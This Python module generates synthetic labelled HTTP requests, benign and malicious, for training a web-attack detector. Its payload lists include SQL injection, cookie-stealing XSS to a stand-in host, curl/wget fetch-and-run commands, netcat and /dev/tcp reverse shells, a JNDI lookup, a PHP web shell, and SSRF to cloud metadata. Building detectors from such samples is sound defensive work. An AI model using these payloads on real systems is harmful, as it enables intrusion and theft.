# SPDX-License-Identifier: Apache-2.0
"""Synthetic traffic injected into route templates (docs/design.md 5.9).

Everything here is generated from public example payloads of the kinds OWASP documents;
there is no real traffic. Each row carries labels for the three Tier 2 questions:
``malicious``, ``category`` and ``severity``.

Payloads are split into a *train* and a *test* pool by index parity, and the test pool is
also obfuscated with transforms the train pool never sees, so a held-out score measures
generalisation to unseen payloads, not memorisation.
"""

from __future__ import annotations

import json
import math
import random
import urllib.parse
from collections.abc import Callable, Iterator
from dataclasses import dataclass, field

from merlon_train import pools

CATEGORIES = [
    "none",
    "sqli",
    "xss",
    "rce",
    "path_traversal",
    "ssrf",
    "credential_stuffing",
    "scraping",
    "business_logic",
]

# category -> (payload, severity). Index parity decides the split.
PAYLOADS: dict[str, list[tuple[str, int]]] = {
    "sqli": [
        ("' OR '1'='1", 3),
        ("1 UNION SELECT username,password FROM users--", 5),
        ("admin'--", 3),
        ("1; DROP TABLE users--", 5),
        ("1' AND SLEEP(5)--", 4),
        ("' OR 1=1#", 3),
        ("1 UNION ALL SELECT NULL,table_name FROM information_schema.tables--", 5),
        ("1' AND (SELECT COUNT(*) FROM users)>0--", 4),
        ("x' OR 'a'='a", 3),
        ("1; EXEC xp_cmdshell('whoami')--", 5),
        ("1' ORDER BY 10--", 3),
        ("') OR ('1'='1", 3),
        ("1 AND extractvalue(1,concat(0x7e,version()))", 4),
        ("1' UNION SELECT load_file('/etc/passwd')--", 5),
    ],
    "xss": [
        ("<script>alert(1)</script>", 3),
        ("<img src=x onerror=alert(document.cookie)>", 4),
        ('"><svg onload=alert(1)>', 3),
        ("javascript:alert(1)", 3),
        ("<iframe src=javascript:alert(1)>", 3),
        ("<body onload=fetch('//x.test/'+document.cookie)>", 4),
        ("'-alert(1)-'", 3),
        ("<details open ontoggle=alert(1)>", 3),
        ("<script>new Image().src='//x.test/?c='+document.cookie</script>", 4),
        ('<a href="jav&#x09;ascript:alert(1)">x</a>', 3),
        ("<math><mtext><script>alert(1)</script>", 3),
        ("<input autofocus onfocus=alert(1)>", 3),
    ],
    "rce": [
        ("; cat /etc/passwd", 5),
        ("| id", 5),
        ("`whoami`", 5),
        ("$(curl http://x.test/s.sh|sh)", 5),
        ("; wget http://x.test/m -O /tmp/m; sh /tmp/m", 5),
        ("&& nc -e /bin/sh x.test 4444", 5),
        ("; ls -la /", 4),
        ("|| ping -c 1 x.test", 4),
        ("${jndi:ldap://x.test/a}", 5),
        ("{{7*7}}", 3),
        ("; bash -i >& /dev/tcp/x.test/4444 0>&1", 5),
        ("<?php system($_GET['c']); ?>", 5),
    ],
    "path_traversal": [
        ("../../../../etc/passwd", 4),
        ("..\\..\\..\\windows\\win.ini", 4),
        ("....//....//....//etc/passwd", 4),
        ("/etc/shadow", 4),
        ("../../../../../proc/self/environ", 4),
        ("..%2f..%2f..%2fetc%2fpasswd", 4),
        ("file:///etc/passwd", 4),
        ("../../app/config/database.yml", 4),
        ("/var/log/../../etc/hosts", 3),
        ("../../../.git/config", 3),
    ],
    "ssrf": [
        ("http://169.254.169.254/latest/meta-data/", 4),
        ("http://localhost:6379/", 4),
        ("http://127.0.0.1:22/", 3),
        ("http://[::1]/admin", 3),
        ("gopher://127.0.0.1:6379/_INFO", 4),
        ("http://metadata.google.internal/computeMetadata/v1/", 4),
        ("http://0x7f000001/", 3),
        ("http://internal.corp.example/admin", 3),
        ("dict://127.0.0.1:11211/stats", 3),
        ("http://2130706433/", 3),
    ],
}

# More payloads (M6c): see pools.py. Appended, so the first ten keep their index and the
# even/odd train/test split still keeps every payload on one side only.
PAYLOADS["path_traversal"].extend(pools.TRAVERSAL)
PAYLOADS["ssrf"].extend(pools.SSRF)
# m16 (ADR 0037): evasion spellings, HTML5 handlers, Windows commands, blind SQL.
PAYLOADS["xss"].extend(pools.XSS_MORE)
PAYLOADS["rce"].extend(pools.RCE_MORE)
PAYLOADS["sqli"].extend(pools.SQLI_MORE)
PAYLOADS["path_traversal"].extend(
    p for p in pools.TRAVERSAL_EVASIONS if p[0] not in {q for q, _ in PAYLOADS["path_traversal"]}
)

# Obfuscations. Train rows use the first group; test rows use both groups.
_TRAIN_TRANSFORMS: list[Callable[[str], str]] = [
    lambda s: s,
    lambda s: urllib.parse.quote(s, safe=""),
    lambda s: s.upper() if s.islower() else s,
]
_TEST_ONLY_TRANSFORMS: list[Callable[[str], str]] = [
    lambda s: urllib.parse.quote(urllib.parse.quote(s, safe=""), safe=""),
    lambda s: s.replace(" ", "/**/"),
    lambda s: "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s)),
    lambda s: s.replace(" ", "%09"),
    lambda s: s + " -- padding " + "x" * 200,
    lambda s: "benign filler text " * 10 + s,
]

_CRS_RULES = {
    "sqli": [942100, 942190, 942270, 942360, 942430],
    "xss": [941100, 941110, 941160, 941390],
    "rce": [932100, 932130, 932160, 932236],
    "path_traversal": [930100, 930110, 930120],
    "ssrf": [934100, 931130],
}

_WORDS = [
    "red",
    "blue",
    "green",
    "shoes",
    "shirt",
    "laptop",
    "phone",
    "book",
    "garden",
    "kitchen",
    "summer",
    "winter",
    "sale",
    "new",
    "cotton",
    "wool",
    "travel",
    "bag",
    "watch",
    "camera",
    "table",
    "chair",
    "lamp",
    "coffee",
    "tea",
    "notebook",
    "pen",
]
_FIRST = ["alex", "sam", "jo", "chris", "pat", "robin", "kim", "lee", "max", "dana"]
# Browser identities are built from parts, so no single user agent string (or operating system)
# is common enough to become a shortcut. Versions stop below the ones the browser test set uses
# (merlon_train.browser_eval, ADR 0033), so that set stays unseen.
_DESKTOP_OS = [
    "Windows NT 10.0; Win64; x64",
    "Macintosh; Intel Mac OS X 10_15_7",
    "X11; Linux x86_64",
    "X11; Ubuntu; Linux x86_64",
    "X11; Fedora; Linux x86_64",
]
_HOSTS = [
    "shop.example",
    "www.example.com",
    "store.example.org",
    "app.example.net",
    "example.co.uk",
    "api.example.com",
    "localhost:8080",
    "127.0.0.1:8080",
    "10.0.0.12",
    "192.168.1.20:3000",
]
_LANGUAGES = [
    "en-US,en;q=0.9",
    "en-GB,en;q=0.9",
    "en-AU,en;q=0.8",
    "de-DE,de;q=0.9,en;q=0.8",
    "fr-FR,fr;q=0.9",
    "es-ES,es;q=0.9,en;q=0.7",
    "ja-JP,ja;q=0.9",
    "en",
]
_PAGE_ACCEPT = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8",
]
_API_ACCEPT = ["application/json", "application/json, text/plain, */*", "*/*"]
# Referers from other sites (ADR 0036): normal visits arrive from search engines, social sites
# and links elsewhere, so a referer to another host is no attack sign. Different strings from
# the fresh browser test's (merlon_train.browser_fresh), which stays unseen.
_OTHER_SITES = [
    "https://www.google.com.au/",
    "https://www.google.co.uk/",
    "https://www.google.de/",
    "https://search.yahoo.com/",
    "https://search.brave.com/",
    "https://yandex.com/",
    "https://t.co/",
    "https://l.facebook.com/",
    "https://out.reddit.com/",
    "https://www.linkedin.com/",
    "https://m.youtube.com/",
    "https://www.pinterest.com/",
    "https://teams.microsoft.com/",
    "android-app://com.slack/",
    "https://forum.example.org/t/gift-ideas/2231",
    "https://blog.example.net/2026/09/buying-guide/",
    "https://mail.yahoo.com/",
]
_REFERER_PATHS = ["", "", "products", "search?q=shoes", "cart", "account", "blog/news"]


# In-app browsers (ADR 0038): an app's web view adds its own suffix after the browser's user
# agent. m16 flagged Instagram's (which only the fresh browser test has) because no training
# row had one. These apps are not Instagram, so that test still measures an unseen one.
IN_APP_SHARE = 0.08


def _in_app_ua(rng: random.Random) -> str:
    v = f"{rng.randint(16, 18)}_{rng.randint(0, 6)}"
    ios = (
        f"Mozilla/5.0 (iPhone; CPU iPhone OS {v} like Mac OS X) AppleWebKit/605.1.15 "
        "(KHTML, like Gecko) Mobile/15E148"
    )
    model = rng.choice(["SM-S918B", "SM-A546B", "Pixel 7", "Pixel 8 Pro", "moto g54"])
    android = (
        f"Mozilla/5.0 (Linux; Android {rng.randint(11, 15)}; {model} Build/UP1A.2310"
        f"{rng.randint(10, 99)}.0{rng.randint(10, 99)}; wv) AppleWebKit/537.36 (KHTML, like Gecko) "
        f"Version/4.0 Chrome/{rng.randint(110, 151)}.0.{rng.randint(6000, 7000)}."
        f"{rng.randint(50, 200)} Mobile Safari/537.36"
    )
    fbav = f"{rng.randint(440, 480)}.0.0.{rng.randint(20, 60)}.{rng.randint(100, 120)}"
    phone = f"iPhone{rng.randint(13, 15)},{rng.randint(2, 5)}"
    tiktok = f"{rng.randint(32, 36)}.{rng.randint(1, 9)}.{rng.randint(0, 5)}"
    return rng.choice(
        [
            f"{ios} [FBAN/FBIOS;FBAV/{fbav};FBBV/{rng.randint(600000000, 699999999)};"
            f"FBDV/{phone};FBMD/iPhone;FBSN/iOS;FBSV/{v.replace('_', '.')};FBSS/3;FBID/phone;"
            "FBLC/en_US;FBOP/5;FBRV/0]",
            f"{android} [FB_IAB/FB4A;FBAV/{fbav};]",
            f"{android} trill_{tiktok.replace('.', '')}0 JsSdk/1.0 NetType/WIFI Channel/googleplay "
            f"AppName/musical_ly app_version/{tiktok} ByteLocale/en ByteFullLocale/en-AU "
            "Region/AU BytedanceWebview/d8a21c6",
            f"{ios} musical_ly_{tiktok} JsSdk/2.0 NetType/WIFI Channel/App Store "
            "ByteLocale/en Region/AU isDarkMode/0 WKWebView/1 BytedanceWebview/d8a21c6",
            f"{ios} [LinkedInApp]/9.{rng.randint(28, 31)}.{rng.randint(1000, 9000)}",
            f"{android} [LinkedInApp]/4.1.{rng.randint(900, 999)}",
            f"{ios} [Pinterest/iOS]",
            f"{ios} Snapchat/13.{rng.randint(10, 60)}.0.{rng.randint(20, 50)} "
            "(like Safari/8618.1.15.10.15, panda)",
            f"{ios} Safari Line/{rng.randint(13, 14)}.{rng.randint(1, 20)}.0",
            f"{ios} MicroMessenger/8.0.{rng.randint(40, 55)}(0x18003{rng.randint(100, 999)}) "
            "NetType/WIFI Language/en",
            f"{ios} GSA/{rng.randint(300, 330)}.0.{rng.randint(600000000, 699999999)} "
            "Mobile/15E148 Safari/604.1",
        ]
    )


def _browser_ua(rng: random.Random) -> str:
    if rng.random() < IN_APP_SHARE:
        return _in_app_ua(rng)
    r = rng.random()
    if r < 0.15:
        v = f"{rng.randint(16, 18)}_{rng.randint(0, 6)}"
        return (
            f"Mozilla/5.0 (iPhone; CPU iPhone OS {v} like Mac OS X) AppleWebKit/605.1.15 "
            f"(KHTML, like Gecko) Version/{v.split('_')[0]}.{v.split('_')[1]} Mobile/15E148 "
            "Safari/604.1"
        )
    if r < 0.27:
        return (
            f"Mozilla/5.0 (Linux; Android {rng.randint(11, 15)}; "
            f"{rng.choice(['SM-S918B', 'Pixel 7', 'Pixel 8 Pro', 'K', 'moto g'])}) "
            f"AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{rng.randint(110, 151)}.0.0.0 "
            "Mobile Safari/537.36"
        )
    os_ = rng.choice(_DESKTOP_OS)
    if r < 0.6:
        tail = f"Chrome/{rng.randint(110, 151)}.0.0.0 Safari/537.36"
        if os_.startswith("Windows") and rng.random() < 0.3:
            tail += f" Edg/{rng.randint(110, 151)}.0.0.0"
        return f"Mozilla/5.0 ({os_}) AppleWebKit/537.36 (KHTML, like Gecko) {tail}"
    if r < 0.88:
        v = rng.randint(102, 147)
        return f"Mozilla/5.0 ({os_}; rv:{v}.0) Gecko/20100101 Firefox/{v}.0"
    return (
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
        f"(KHTML, like Gecko) Version/{rng.randint(15, 18)}.{rng.randint(0, 6)} Safari/605.1.15"
    )


_BOT_UAS = [
    "python-requests/2.32",
    "Scrapy/2.11",
    "curl/8.5.0",
    "Go-http-client/1.1",
    "okhttp/4.12",
]


@dataclass
class Row:
    """One labelled request, in the input format of ``merlon-state``."""

    request: dict
    malicious: int
    category: str
    severity: int | None
    source: str = "synthetic"
    meta: dict = field(default_factory=dict)

    def to_json(self) -> str:
        return json.dumps(
            {
                "request": self.request,
                "malicious": self.malicious,
                "category": self.category,
                "severity": self.severity,
                "source": self.source,
                "meta": self.meta,
            },
            separators=(",", ":"),
        )


@dataclass(frozen=True)
class Route:
    template: str
    method: str
    kind: str  # "query" | "path" | "json" | "form" | "login" | "search" | "fetch"
    sensitive: bool = False


ROUTES = [
    Route("/search", "GET", "search"),
    Route("/api/orders/{id}", "GET", "path"),
    Route("/api/products/{id}", "GET", "path"),
    Route("/api/orders", "POST", "json"),
    Route("/api/profile", "POST", "json", True),
    Route("/api/login", "POST", "login", True),
    Route("/contact", "POST", "form"),
    Route("/files/download", "GET", "query"),
    Route("/api/import", "POST", "fetch", True),
    Route("/admin/users", "GET", "query", True),
]


def _shopper_phrase(rng: random.Random) -> str:
    """Normal input with the punctuation people type: prices, ranges, sizes, quotes (ADR 0034).

    Without these the model learns that ``<``, ``$``, ``/`` or ``&`` in a value is an attack."""
    a, b = rng.sample(_WORDS, 2)
    n = rng.choice([5, 10, 20, 25, 50, 99, 100, 150, 200, 500])
    return rng.choice(
        [
            f"{a} < ${n}",
            f"{a} under ${n}",
            f"{a} > {n}",
            f"{a} ${n}-${n * 2}",
            f"{a}-{b}",
            f"{a} & {b}",
            f"{a} / {b}",
            f"{a}/{b}",
            f'"{a} {b}"',
            f"{a} ({b})",
            f"{a}: {b}",
            f"{n}% {a}",
            f"{a} + {b}",
            f"{a}'s {b}",
            f"{a}, {b}",
            f"{a} #{n}",
            f"{a}? {b}!",
            f"{a} - {b}",
            f"{a} @ {b}",
            f"{a} x{n}",
            f"{a}; {b}",
            f"{a} {n}*{n}",
            f"{a}... {b}",
            f"{a} ~{n}",
        ]
    )


def typed_text(rng: random.Random) -> str:
    """Free text people type, with the punctuation attack payloads also use (ADR 0038): pipes
    between profile tags, brackets, arrows and hearts, a rich-text editor's harmless markup, the
    ``C:\\fakepath\\`` name browsers send for a chosen file, markdown code, a JSON filter,
    template placeholders, breadcrumbs, percentages and prices. m16 learned that a pipe was a
    command because no normal value had one; the data audit's value-character check now looks
    for this."""
    a, b, c = rng.sample(_WORDS, 3)
    n = rng.randint(2, 99)
    return rng.choice(
        [
            f"{a} | {b} | {c}",
            f"{a.title()} lover | {b} fan",
            f"{a}|{b}|{c}",
            f"{a} ({b}, size {n})",
            f"{a} :) see you at the {b}",
            f"{a} -> {b}",
            f"{a} <3",
            f"<p>{a} {b}</p>",
            f"<p><b>{a}</b> {b}</p><p>{c}</p>",
            f'<a href="https://{a}.example/{b}">{c}</a>',
            f"{a}<br>{b}",
            f"<ul><li>{a}</li><li>{b}</li></ul>",
            f"C:\\fakepath\\{a}-{n}.jpg",
            f"Documents\\{a}\\{b}.pdf",
            f"use `{a}` not `{b}`",
            f"the `{a}_id` field is empty",
            f'{{"{a}":"{b}","qty":{n}}}',
            f"Hi {{first_name}}, your {a} is ready",
            f"{n}% off {a} (was ${n + 10})",
            f"{a} [{b}] ({n}%)",
            f"{a} (${n}) | {b} (${n * 2})",
            f"Home > {a.title()} > {b.title()}",
            f"<em>{a}</em> {b}",
            f"{a} >> {b}",
            f"{a} (<{n} kg)",
        ]
    )


def rich_text(rng: random.Random) -> str:
    """What a rich-text editor posts (a comment, a product description, a CMS page): harmless
    markup around ordinary words (ADR 0038)."""
    a, b, c, d = rng.sample(_WORDS, 4)
    return rng.choice(
        [
            f"<p>The {a} and the {b} arrived.</p><p>Thanks for the {c}!</p>",
            f"<p>{a.title()} <strong>{b}</strong> with {c}</p>",
            f"<h2>{a.title()} guide</h2><p>Pick a {b} that suits your {c}.</p>",
            f"<ul><li>{a}</li><li>{b}</li><li>{c}</li></ul>",
            f'<p>See <a href="https://{a}.example/{b}">our {c} page</a> for {d}.</p>',
            f"<blockquote>Great {a}</blockquote><p>{b.title()} was fine.</p>",
            f"<p>{a.title()}<br>{b}<br>{c}</p>",
            f"<p><em>Note:</em> the {a} ships with a {b}.</p>",
        ]
    )


def _benign_value(rng: random.Random) -> str:
    r = rng.random()
    if r < 0.22:
        return " ".join(rng.choices(_WORDS, k=rng.randint(1, 3)))
    if r < 0.34:
        return _shopper_phrase(rng)
    if r < 0.60:
        return typed_text(rng)
    if r < 0.69:
        return str(rng.randint(1, 99999))
    if r < 0.77:
        return f"{rng.choice(_FIRST)}.{rng.choice(_FIRST)}{rng.randint(1, 99)}@example.com"
    if r < 0.84:
        return f"2026-{rng.randint(1, 12):02d}-{rng.randint(1, 28):02d}"
    if r < 0.92:
        return f"O'{rng.choice(['Brien', 'Neil', 'Connor'])} and sons"  # apostrophes are normal
    return rng.choice(["select a size", "union station", "drop off point", "script writing tips"])


# Browsers send a session cookie on most visits; the state shows only that one was present.
COOKIE_SHARE = 0.5


def _headers(rng: random.Random, bot: bool = False, *, post: bool = False) -> list[list[str]]:
    """Request headers: a bot's few, or a browser's fuller set (language, encoding, fetch
    metadata, referer, origin on a post, often a cookie), varied so no single header is a
    shortcut."""
    host = rng.choice(_HOSTS)
    if bot:
        return [
            ["host", host],
            ["user-agent", rng.choice(_BOT_UAS)],
            ["accept", rng.choice(["*/*", "application/json", "text/html,application/json"])],
        ]
    page = rng.random() < 0.6
    h = [
        ["host", host],
        ["user-agent", _browser_ua(rng)],
        ["accept", rng.choice(_PAGE_ACCEPT if page else _API_ACCEPT)],
    ]
    if rng.random() < 0.85:
        h.append(["accept-language", rng.choice(_LANGUAGES)])
    if rng.random() < 0.85:
        h.append(["accept-encoding", rng.choice(["gzip, deflate, br", "gzip, deflate, br, zstd"])])
    if page and rng.random() < 0.6:
        h += [["sec-fetch-dest", "document"], ["sec-fetch-mode", "navigate"]]
    scheme = "http" if host[0].isdigit() or host.startswith("localhost") else "https"
    if post or rng.random() < 0.6:
        if not post and rng.random() < 0.3:
            h.append(["referer", rng.choice(_OTHER_SITES)])
        else:
            h.append(["referer", f"{scheme}://{host}/{rng.choice(_REFERER_PATHS)}"])
    if post and rng.random() < 0.85:
        h.append(["origin", f"{scheme}://{host}"])
    if rng.random() < COOKIE_SHARE:
        h.append(["cookie", f"sid={rng.getrandbits(64):016x}"])
    return h


_LOGIN_PATHS = [
    "/api/login",
    "/login",
    "/signin",
    "/auth/login",
    "/account/login",
    "/users/sign_in",
    "/api/v1/auth/login",
    "/session",
]


def _password(rng: random.Random) -> str:
    r = rng.random()
    if r < 0.4:
        word = rng.choice(_WORDS) + rng.choice(["", "-", "_", "."]) + rng.choice(_WORDS)
        return word.capitalize() + str(rng.randint(1, 9999)) + rng.choice(["", "!", "#", "?"])
    alphabet = "abcdefghijkmnopqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789-_!@#$%"
    return "".join(rng.choice(alphabet) for _ in range(rng.randint(8, 24)))


def _login_request(rng: random.Random, *, bot: bool, user: str | None = None) -> dict:
    """A sign-in POST in one of many real-world shapes (paths, JSON or form, field names).

    Normal sign-ins and credential stuffing share this builder, so they differ only in what
    actually tells them apart: the failure and per-address rates set by the caller, and the
    client (stuffing is more often a bot). ``user`` overrides the user field (an injection)."""
    path = rng.choice(_LOGIN_PATHS)
    if user is None:
        name = f"{rng.choice(_FIRST)}{rng.choice(['', '.', '_'])}{rng.choice(_FIRST)}"
        user = (
            f"{name}{rng.randint(1, 999)}@{rng.choice(['example.com', 'example.org', 'mail.test'])}"
            if rng.random() < 0.6
            else f"{name}{rng.randint(1, 99)}"
        )
    user_key = rng.choice(["email", "username", "login", "user"])
    pass_key = rng.choice(["password", "password", "pass", "pwd"])
    fields = {user_key: user, pass_key: _password(rng)}
    if rng.random() < 0.3:
        fields["remember_me"] = rng.choice(["1", "true", "on"])
    if rng.random() < 0.3:
        fields["csrf_token"] = "".join(rng.choice("0123456789abcdef") for _ in range(32))
    headers = _headers(rng, bot=bot, post=True)
    if rng.random() < 0.5:
        headers.append(["content-type", "application/json"])
        body = json.dumps(fields)
    else:
        headers.append(["content-type", "application/x-www-form-urlencoded"])
        body = urllib.parse.urlencode(fields)
    return {
        "method": "POST",
        "target": path,
        "headers": headers,
        "body": body,
        "route": path,
        "sensitive": True,
    }


def _build_request(
    rng: random.Random, route: Route, value: str, *, inject_in: str, key: str | None = None
) -> dict:
    """Builds a request carrying ``value`` at ``inject_in`` (query/path/json/form/header), or a
    bare GET without it (``none``).

    ``key`` names the query parameter, JSON field or form field that carries it (random if None)."""
    headers = _headers(rng)
    path = route.template.replace("{id}", str(rng.randint(1, 9999)))
    target, body = path, ""
    benign = _benign_value
    if inject_in == "path" and "{id}" in route.template:
        target = route.template.replace("{id}", urllib.parse.quote(value, safe="%"))
    elif inject_in == "none" and route.method == "GET":
        pass  # a page or resource load without a query string
    elif route.method == "GET":
        name = key or rng.choice(["q", "name", "file", "url", "id"])
        target = (
            f"{path}?{name}={urllib.parse.quote(value, safe='%') if inject_in != 'raw' else value}"
        )
        if rng.random() < 0.5:
            target += f"&page={rng.randint(1, 5)}"
    elif route.kind == "form":
        headers.append(["content-type", "application/x-www-form-urlencoded"])
        body = (
            f"name={urllib.parse.quote(benign(rng))}"
            f"&{key or 'message'}={urllib.parse.quote(value, safe='%')}"
        )
    else:
        headers.append(["content-type", "application/json"])
        field_name = key or rng.choice(["comment", "name", "address", "note", "url"])
        body = json.dumps({"id": rng.randint(1, 999), field_name: value, "qty": rng.randint(1, 4)})
    if inject_in == "header":
        headers = [h for h in headers if h[0] != "referer"]
        headers.append(["referer", value])
    return {
        "method": route.method,
        "target": target,
        "headers": headers,
        "body": body,
        "route": route.template,
        "sensitive": route.sensitive,
    }


def _crs_for(rng: random.Random, category: str, *, evasive_rate: float = 0.35) -> dict | None:
    if category not in _CRS_RULES or rng.random() < evasive_rate:
        return None
    rules = rng.sample(_CRS_RULES[category], k=rng.randint(1, min(3, len(_CRS_RULES[category]))))
    return {"score": 3 * len(rules) + rng.choice([0, 2]), "rules": rules}


# Share of benign rows that are sign-ins. Above the 1-in-10 a uniform route pick gives, so
# sign-in-shaped requests are not mostly credential stuffing in the training data (ADR 0033).
BENIGN_LOGIN_SHARE = 0.25
# Share of benign GETs without a query string (ADR 0036). Without them every bare GET in the
# training data was an attack (scraping, or a payload in the path).
BARE_GET_SHARE = 0.35


def _route_rate(rng: random.Random) -> int:
    """Requests per minute on a route: mostly quiet, sometimes a busy site's popular page.

    Busy routes overlap scraping's counters, so only the per-address rate marks scraping."""
    if rng.random() < 0.6:
        return rng.randint(0, 120)
    return int(10 ** rng.uniform(math.log10(120), math.log10(5000)))


def _ordinary_rate(rng: random.Random) -> dict:
    """Rate counters of an ordinary request. Payload attacks get the same counters as normal
    requests, so the model has to read the request, not the rates (ADR 0034)."""
    return {"ip_per_min": rng.randint(0, 30), "route_per_min": _route_rate(rng)}


def _sign_in_rate(rng: random.Random) -> dict:
    """A busy site's sign-in route sees many requests; one person mistypes now and then."""
    return {
        "ip_per_min": rng.randint(0, 12),
        "route_per_min": rng.randint(0, 600),
        "failed_auth_15m": rng.choice([0, 0, 0, 1, 2, 3]),
    }


def benign_row(rng: random.Random) -> Row:
    if rng.random() < BENIGN_LOGIN_SHARE:
        route = next(r for r in ROUTES if r.kind == "login")
    else:
        route = rng.choice([r for r in ROUTES if r.kind != "login"])
    if route.kind == "login":
        req = _login_request(rng, bot=rng.random() < 0.05)
        req["rate"] = _sign_in_rate(rng)
    else:
        bare = route.method == "GET" and rng.random() < BARE_GET_SHARE
        req = _build_request(rng, route, _benign_value(rng), inject_in="none" if bare else "query")
        req["rate"] = _ordinary_rate(rng)
    # A few benign requests trip a weak CRS rule, so "any CRS hit" is not a shortcut.
    if rng.random() < 0.06:
        req["crs"] = {
            "score": rng.choice([2, 3, 5]),
            "rules": [rng.choice([942100, 941100, 920350])],
        }
    return Row(req, 0, "none", 1, meta={"route": route.template})


def pick_payload(rng: random.Random, category: str, split: str) -> tuple[str, int, int]:
    """``(value, severity, index)``: a payload of ``category`` from the split's pool (odd
    indexes are test-only), rewritten by one of the split's transforms."""
    pool = PAYLOADS[category]
    want_odd = split == "test"
    idx = rng.choice([i for i in range(len(pool)) if (i % 2 == 1) == want_odd])
    payload, severity = pool[idx]
    transforms = (
        _TRAIN_TRANSFORMS if split == "train" else _TRAIN_TRANSFORMS + _TEST_ONLY_TRANSFORMS
    )
    return rng.choice(transforms)(payload), severity, idx


def attack_row(rng: random.Random, category: str, *, split: str) -> Row:
    if category == "credential_stuffing":
        req = _login_request(rng, bot=rng.random() < 0.6)
        req["rate"] = {
            "ip_per_min": rng.randint(40, 400),
            "route_per_min": rng.randint(0, 3000),
            "failed_auth_15m": rng.randint(15, 300),
        }
        return Row(req, 1, category, 3, meta={"split": split})
    if category == "scraping":
        route = Route("/api/products/{id}", "GET", "path")
        req = _build_request(rng, route, str(rng.randint(1, 99999)), inject_in="path")
        req["headers"] = _headers(rng, bot=rng.random() < 0.7)
        req["rate"] = {"ip_per_min": rng.randint(90, 600), "route_per_min": rng.randint(300, 3000)}
        return Row(req, 1, category, 2, meta={"split": split})
    if category == "business_logic":
        route = Route("/api/orders", "POST", "json")
        tamper = rng.choice(
            [
                {"qty": -rng.randint(1, 20)},
                {"price": 0.01},
                {"discount": 100},
                {"role": "admin"},
                {"is_admin": True},
                {"user_id": rng.randint(1, 50)},
                {"total": -1},
            ]
        )
        req = _build_request(rng, route, "x", inject_in="query")
        body = json.loads(req["body"])
        body.update(tamper)
        req["body"] = json.dumps(body)
        req["rate"] = _ordinary_rate(rng)
        return Row(req, 1, category, 3, meta={"split": split})

    value, severity, idx = pick_payload(rng, category, split)
    if category in ("sqli", "xss") and rng.random() < 0.15:
        # Injection through a sign-in form: the same shapes as a normal sign-in, so the model
        # has to look at the field values, not the route.
        req = _login_request(rng, bot=rng.random() < 0.3, user=value)
        req["rate"] = _sign_in_rate(rng)
        crs = _crs_for(rng, category)
        if crs:
            req["crs"] = crs
        return Row(req, 1, category, severity, meta={"split": split, "payload_idx": idx})
    route = rng.choice([r for r in ROUTES if r.kind != "login"])
    where = rng.choice(["query", "query", "path", "header"])
    req = _build_request(rng, route, value, inject_in=where)
    req["rate"] = _ordinary_rate(rng)
    crs = _crs_for(rng, category)
    if crs:
        req["crs"] = crs
    return Row(req, 1, category, severity, meta={"split": split, "payload_idx": idx})


def generate(n: int, *, split: str, seed: int, attack_fraction: float = 0.5) -> Iterator[Row]:
    """Yields ``n`` rows for ``split`` ("train" or "test")."""
    rng = random.Random(f"{seed}:{split}")
    attack_cats = [c for c in CATEGORIES if c != "none"]
    for _ in range(n):
        if rng.random() < attack_fraction:
            yield attack_row(rng, rng.choice(attack_cats), split=split)
        else:
            yield benign_row(rng)
